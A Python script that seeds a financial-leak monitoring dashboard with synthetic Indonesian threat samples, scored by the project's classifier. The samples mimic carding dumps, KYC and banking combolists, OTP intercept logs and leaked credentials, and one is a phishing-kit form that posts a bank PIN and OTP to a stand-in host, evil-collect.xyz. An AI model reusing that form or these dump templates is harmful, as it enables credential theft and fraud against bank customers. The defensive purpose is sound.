"""Seed the database with synthetic demo threats.

Each item below supplies only *content* — realistic synthetic leak text — plus
where it came from and when. Every verdict (detected entities, risk score,
severity, institution tags, masking) is computed by running that content through
``app.pipeline.classify``: the same function the live collectors use. Nothing is
declared by hand.

That matters because the reverse was true and it was misleading. This file used
to hand-write every score and entity list without ever calling the scanner or
the scorer, so the dashboard showed a threat landscape the code contradicted —
13 of 20 rows carried a severity the scorer disagreed with, one by 81 points,
and 4 held nothing detectable at all. The severity mix is therefore no longer
fixed: it is whatever the scorer decides, and it changes when the scorer does.

Content that yields no entity is skipped, not invented, because the live
pipeline drops it too.

The card numbers are synthetic but Luhn-valid on real Indonesian BINs, so the
classifier engages with them as it would with a real dump. The NIK values are
deliberately *not* Luhn-valid: a 16-digit number passing Luhn is treated as a
credit card, and that is the disambiguation the classifier exists to get right.

Usage: python -m scripts.seed_demo
"""

from __future__ import annotations

import asyncio
import hashlib
import uuid
from datetime import datetime, timedelta, timezone

from sqlalchemy import text

from app.crypto import encrypt
from app.database import async_session, init_db
from app.models.audit import AuditLog, fingerprint
from app.models.threat import Severity, SourceType, Threat, ThreatStatus
from app.models.webhook import WebhookSubscription
from app.pipeline import classify

# ──────────────────────────────────────────────────────
# 3 CRITICAL threats
# ──────────────────────────────────────────────────────

CRITICAL_THREATS = [
    {
        "source_type": SourceType.TELEGRAM,
        "source_url": "https://t.me/cc_dump_indo/1547",
        "raw_content": (
            "MEGA DUMP - 240.000 kartu kredit nasabah BRI\n"
            "Format: CC|EXP|CVV|NAMA|ALAMAT|NO_HP\n"
            "4052900000000000|12/27|321|BUDI SANTOSO|JL SUDIRMAN 45 JAKARTA|081234567890\n"
            "4052900000000018|03/28|445|SITI RAHAYU|JL GATOT SUBROTO 12 BANDUNG|081298765432\n"
            "4052900000000026|08/27|112|AGUS PRATAMA|JL DIPONEGORO 8 SURABAYA|081356789012\n"
            "... [240.247 baris lainnya]\n"
            "Tested 95% live. Price: $5000 for full dump. DM @darkdealer_id\n"
            "Tags: #BRI #kartukredit #carding #indonesia #freshcc"
        ),
        "status": ThreatStatus.VERIFIED,
        "hours_ago": 6,
    },
    {
        "source_type": SourceType.TELEGRAM,
        "source_url": "https://t.me/findata_id/3201",
        "raw_content": (
            "KYC DUMP E-WALLET INDONESIA\n"
            "89.000 record: NIK + Selfie + No HP + Alamat\n"
            "Platform: DANA, OVO, GoPay, ShopeePay\n"
            "NIK: 3201011506900001 | Nama: Ahmad Fauzi | HP: 081234567890 | Selfie: [img]\n"
            "NIK: 3573015506850002 | Nama: Dewi Lestari | HP: 081298765432 | Selfie: [img]\n"
            "NIK: 3175021506780003 | Nama: Rudi Hartono | HP: 081356789012 | Selfie: [img]\n"
            "... [89.247 baris lainnya]\n"
            "Full package $3000. Sample gratis 100 record. DM"
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 3,
    },
    {
        "source_type": SourceType.PASTE,
        "source_url": "https://pastebin.com/Xk9mNp4R",
        "raw_content": (
            "=== COMBOLIST BANKING INDONESIA 2026 ===\n"
            "12.450 akun internet banking verified\n"
            "Bank: BCA, Mandiri, BNI\n"
            "Format: email|password|bank|last_login\n"
            "user1@gmail.com|BcaKu2026!|BCA|2026-03-15\n"
            "admin@company.co.id|Mandiri_Secure1|Mandiri|2026-03-14\n"
            "finance@corp.id|BNI!Banking99|BNI|2026-03-16\n"
            "... [12.447 baris lainnya]\n"
            "Source: phishing campaign Jan-Mar 2026\n"
            "90% tested valid. Premium list."
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 12,
    },
]

# ──────────────────────────────────────────────────────
# 5 HIGH threats
# ──────────────────────────────────────────────────────

HIGH_THREATS = [
    {
        "source_type": SourceType.PASTE,
        "source_url": "https://pastebin.com/Yz7bWq2K",
        "raw_content": (
            "NPWP Dump - 3.200 Wajib Pajak Indonesia\n"
            "NPWP: 01.234.567.8-901.234 | PT Sejahtera Abadi | Jakarta\n"
            "NPWP: 02.345.678.9-012.345 | CV Maju Bersama | Surabaya\n"
            "NPWP: 03.456.789.0-123.456 | Yayasan Peduli | Bandung\n"
            "... [3.197 baris lainnya]\n"
            "Cocok untuk penipuan pajak. Dijual murah."
        ),
        "status": ThreatStatus.VERIFIED,
        "hours_ago": 18,
    },
    {
        "source_type": SourceType.TELEGRAM,
        "source_url": "https://t.me/bank_leak_idn/892",
        "raw_content": (
            "Nomor rekening BSI & BTN - 5.400 account\n"
            "Rek BSI: 7001234567890 | Saldo: Rp 45.000.000 | Nama: Hasan\n"
            "Rek BTN: 0012345678901 | Saldo: Rp 12.500.000 | Nama: Fatimah\n"
            "Include mutasi 6 bulan terakhir.\n"
            "DM for price. Bulk discount available."
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 8,
    },
    {
        "source_type": SourceType.GITHUB,
        "source_url": "https://github.com/threat-actor/phish-bca/blob/main/index.html",
        "raw_content": (
            "<!-- Phishing Kit BCA KlikBCA -->\n"
            "<title>KlikBCA - Internet Banking</title>\n"
            "<form action='https://evil-collect.xyz/grab.php' method='POST'>\n"
            "  <input name='user_id' placeholder='User ID BCA'>\n"
            "  <input name='pin' type='password' placeholder='PIN Internet Banking'>\n"
            "  <input name='otp' placeholder='Kode OTP / KeyBCA'>\n"
            "</form>\n"
            "<!-- Hosted on GitHub Pages, auto-deploy from this repo -->"
        ),
        "status": ThreatStatus.VERIFIED,
        "hours_ago": 24,
    },
    {
        "source_type": SourceType.PASTE,
        "source_url": "https://pastebin.com/Mn0pQr34",
        "raw_content": (
            "OTP Intercept Log - Permata & CIMB Niaga\n"
            "Nasabah: +6281234567890 | OTP: 847291 | Bank: Permata | Time: 2026-03-17 14:23\n"
            "Nasabah: +6285678901234 | OTP: 193847 | Bank: CIMB | Time: 2026-03-17 14:25\n"
            "Nasabah: +6287890123456 | OTP: 562914 | Bank: Permata | Time: 2026-03-17 14:28\n"
            "SS7 intercept aktif. Realtime feed tersedia."
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 15,
    },
]

# ──────────────────────────────────────────────────────
# 8 MEDIUM threats
# ──────────────────────────────────────────────────────

MEDIUM_THREATS = [
    {
        "source_type": SourceType.PASTE,
        "source_url": "https://pastebin.com/Ab3cDe45",
        "raw_content": (
            "Small leak - 120 akun m-banking BRI\n"
            "081234567890|pin123456|BRI\n"
            "081298765432|bripwd99|BRI\n"
            "Batch kecil, mungkin dari phishing lokal."
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 40,
    },
    {
        "source_type": SourceType.GITHUB,
        "source_url": "https://github.com/intern2026/tugas-akhir/blob/main/.env.production",
        "raw_content": (
            "# Accidentally committed production credentials\n"
            "MANDIRI_API_KEY=sk_live_mandiri_abc123def456\n"
            "MANDIRI_SECRET=prod_secret_mandiri_2026\n"
            "DB_URL=postgres://mandiri_admin:M4nd1r1Pr0d!@db.mandiri-api.co.id/production"
        ),
        "status": ThreatStatus.MITIGATED,
        "hours_ago": 72,
    },
    {
        "source_type": SourceType.TELEGRAM,
        "source_url": "https://t.me/indo_leak_alert/1305",
        "raw_content": (
            "Jual data mutasi rekening Danamon 2025-2026\n"
            "800 record, include nama, no rek, saldo terakhir\n"
            "DM for sample. Harga nego."
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 10,
    },
    {
        "source_type": SourceType.GITHUB,
        "source_url": "https://github.com/dev-test/project/blob/main/test_data.csv",
        "raw_content": (
            "nama,nik,no_rekening_bni,saldo\n"
            "Ahmad Wijaya,3201011506900001,0091234567890,15000000\n"
            "Siti Nurhaliza,3573015506850002,0181234567890,8500000\n"
            "Committed by intern, contains real customer data."
        ),
        "status": ThreatStatus.MITIGATED,
        "hours_ago": 96,
    },
    {
        "source_type": SourceType.PASTE,
        "source_url": "https://pastebin.com/Fg6hIj78",
        "raw_content": (
            "Data NPWP perusahaan Jakarta 2026\n"
            "NPWP: 04.567.890.1-234.567 | PT Makmur Jaya | Senen\n"
            "NPWP: 05.678.901.2-345.678 | CV Berkah Abadi | Menteng\n"
            "300 record total."
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 55,
    },
    {
        "source_type": SourceType.GOOGLE_DORK,
        "source_url": "https://www.google.com/search?q=shopeepay+breach+2026",
        "raw_content": (
            "Breach: ShopeePay2026\n"
            "Date: 2026-02-28\n"
            "Records: 8.200 Indonesian users\n"
            "Data: email, hashed_password, phone\n"
            "No financial data exposed directly."
        ),
        "status": ThreatStatus.VERIFIED,
        "hours_ago": 168,
    },
    {
        "source_type": SourceType.GITHUB,
        "source_url": "https://github.com/random/backup/blob/main/db_dump.sql",
        "raw_content": (
            "-- Database dump from staging server\n"
            "INSERT INTO nasabah VALUES ('BCA', '0121234567890', 'Andi Wijaya', '3201011506900001', 25000000);\n"
            "INSERT INTO nasabah VALUES ('BCA', '0131234567890', 'Dewi Sari', '3573015506850002', 18000000);\n"
            "-- Contains 450 rows of customer data"
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 120,
    },
    {
        "source_type": SourceType.TELEGRAM,
        "source_url": "https://t.me/cc_dump_indo/1120",
        "raw_content": (
            "CC Mega Bank - small batch\n"
            "4265040000000008|01/28|654|RUDI HERMAWAN|JAKARTA\n"
            "4265050000000007|05/28|321|ANA SUSANTI|BEKASI\n"
            "50 kartu, tested 70% live."
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 28,
    },
]

# ──────────────────────────────────────────────────────
# 4 LOW threats
# ──────────────────────────────────────────────────────

LOW_THREATS = [
    {
        "source_type": SourceType.TELEGRAM,
        "source_url": "https://t.me/findata_id/2890",
        "raw_content": (
            "Re-share dari 2024: data lama nasabah Bank Jago\n"
            "Sudah expired, kebanyakan akun sudah ditutup.\n"
            "Posting ulang dari channel lain."
        ),
        "status": ThreatStatus.FALSE_POSITIVE,
        "hours_ago": 480,
    },
    {
        "source_type": SourceType.PASTE,
        "source_url": "https://pastebin.com/Qr5sTu67",
        "raw_content": (
            "Test data - looks like financial records but possibly fake\n"
            "CC: 1234567890123456 (fails Luhn)\n"
            "NIK: 9999990000000000 (invalid province)\n"
            "Likely honeypot or training data."
        ),
        "status": ThreatStatus.FALSE_POSITIVE,
        "hours_ago": 360,
    },
    {
        "source_type": SourceType.TELEGRAM,
        "source_url": "https://t.me/indo_leak_alert/980",
        "raw_content": (
            "Ada yang punya data Jenius?\n"
            "Saya cari buat riset kampus.\n"
            "Bukan untuk tujuan jahat, hanya research."
        ),
        "status": ThreatStatus.NEW,
        "hours_ago": 200,
    },
    {
        "source_type": SourceType.GOOGLE_DORK,
        "source_url": "https://www.google.com/search?q=bukopin+data+leak+2023",
        "raw_content": (
            "Breach: OldBukopinLeak (originally from 2023)\n"
            "Re-indexed by HIBP. 1.200 email+password combos.\n"
            "Most passwords already rotated."
        ),
        "status": ThreatStatus.MITIGATED,
        "hours_ago": 600,
    },
]


ALL_THREATS = CRITICAL_THREATS + HIGH_THREATS + MEDIUM_THREATS + LOW_THREATS


async def seed() -> None:
    await init_db()

    async with async_session() as session:
        # Clean existing demo data (child tables first for FK safety)
        for table in ("alerts", "audit_logs", "webhook_subscriptions", "threats"):
            await session.execute(text(f"DELETE FROM {table}"))
        await session.commit()

        now = datetime.now(timezone.utc)
        threat_ids: list[uuid.UUID] = []
        skipped: list[str] = []
        by_severity: dict[str, int] = {}

        for d in ALL_THREATS:
            created = now - timedelta(hours=d["hours_ago"])
            content = d["raw_content"]

            # Every verdict below is computed by the production classifier and
            # scorer via the same classify() the collectors use — nothing here
            # is asserted by hand. Rows the scanner finds nothing in are skipped
            # rather than invented, because the live pipeline would drop them
            # too: a demo that shows threats the code cannot produce is not a
            # demo of the code.
            result = classify(
                content,
                posted_at=created,
                source_label=d["source_type"].value.lower(),
            )
            if result is None:
                skipped.append(d["source_url"])
                continue

            tid = uuid.uuid4()
            threat_ids.append(tid)
            by_severity[result.severity.value] = (
                by_severity.get(result.severity.value, 0) + 1
            )
            threat = Threat(
                id=tid,
                source_type=d["source_type"],
                source_url=d["source_url"],
                raw_content=result.stored_raw,
                content_preview=result.preview,
                detected_entities={
                    "entities": [e.to_dict() for e in result.entities],
                    "count": len(result.entities),
                },
                content_hash=hashlib.sha256(content.encode()).hexdigest(),
                risk_score=result.risk.score,
                severity=result.severity,
                status=d["status"],
                institution_tags=result.institution_tags,
                # Left NULL deliberately. Seeded rows were never collected from
                # anywhere, so they have no real publication-to-detection gap;
                # setting this to created_at would report a measured MTTD of
                # zero — i.e. instant detection — which is the single most
                # flattering number in the product and the least earned. MTTD
                # only becomes measurable against live collection.
                source_published_at=None,
                created_at=created,
                updated_at=created,
            )
            session.add(threat)

        # Demo webhook subscribers (SOC / CSIRT) so the alert feature is populated.
        session.add_all([
            WebhookSubscription(
                url="https://soc.bri.co.id/hooks/shark-fin",
                institution="BRI", min_severity="HIGH",
                secret_ciphertext=encrypt("demo-bri-soc-secret"),
            ),
            WebhookSubscription(
                url="https://csirt-fintech.id/ingest", institution="AFTECH",
                min_severity="CRITICAL",
                secret_ciphertext=encrypt("demo-aftech-csirt-secret"),
            ),
        ])

        # A few audit entries so the trail is non-empty on a fresh demo.
        demo_key = fingerprint("sharkfin-demo-key-2026")
        session.add_all([
            AuditLog(
                action="threat.status_update", actor=demo_key,
                target_id=threat_ids[0],
                detail={"from": "NEW", "to": "VERIFIED", "note": "Dikonfirmasi analis SOC"},
                created_at=now - timedelta(hours=5),
            ),
            AuditLog(
                action="report.export", actor=demo_key, target_id=threat_ids[0],
                detail={"format": "ojk"}, created_at=now - timedelta(hours=4, minutes=30),
            ),
            AuditLog(
                action="webhook.register", actor=demo_key, target_id=None,
                detail={"institution": "BRI", "min_severity": "HIGH"},
                created_at=now - timedelta(hours=4),
            ),
        ])

        await session.commit()

    print(f"Seeded {len(threat_ids)} of {len(ALL_THREATS)} demo threats "
          f"(severity computed by the scorer, not declared):")
    for sev in ("CRITICAL", "HIGH", "MEDIUM", "LOW"):
        print(f"  {sev}: {by_severity.get(sev, 0)}")
    if skipped:
        print(f"\nSkipped {len(skipped)} — no financial entity detected, so the "
              f"live pipeline would drop them too:")
        for url in skipped:
            print(f"  - {url}")
    print("\nSeeded 2 webhook subscribers + 3 audit entries.")
    print("MTTD: unmeasurable on seed data (no real publication time).")
    print("Done.")


if __name__ == "__main__":
    asyncio.run(seed())
